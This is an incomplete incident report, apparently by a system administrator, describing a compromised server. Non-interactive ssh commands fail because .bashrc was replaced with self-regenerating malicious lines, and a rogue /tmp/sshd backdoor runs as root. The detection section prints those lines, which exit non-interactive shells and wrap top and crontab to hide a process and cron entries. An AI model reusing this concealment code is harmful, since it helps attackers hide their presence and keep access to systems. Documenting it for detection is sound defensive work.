# Simptom

The ssh non-interactive commands not working anymore. For example:
`ssh ubuntu@IP 'ls -al'`
returned empty string all the time. 
One effect of this was that all ansible playbooks executions failed.   
If I tried to ssh first on the machine and then running the command everything was fine. 

# Detection
In `.bashrc` we had only this 3 line (the old content was removed).
```
[[ $- != i ]] && [[ -z "$SSH_TTY" ]] && ! [[ "$SSH_ORIGINAL_COMMAND" =~ (^|/)scp|rsync ]] && ! [[ "$SSH_SUBSYSTEM" =~ sftp ]] && exit 0
top() { trap 'tput cnorm' INT; tput civis; { script -q -c "/usr/bin/top" /dev/null | sed -e '/>_/d' -e '/3469870/d'; } || /usr/bin/top; tput cnorm; }
crontab() { --- 2>&1 | sed 's/---/crontab/' 2>/dev/null; }
```
Removing this lines or the entire `.bashrc` recreated the file immediately.

When I've tried to do a `ps` on the process that was hiddent in the `.bashrc` I've found:
```
root     3906174       1  0 10:11 ?        00:00:05 /tmp/sshd
```
This is a backdoor sshd that has the scope of avoiding any SSH Hardening or extra safety configs.   

# Root Cause

# Quick Action

# Mitigation 
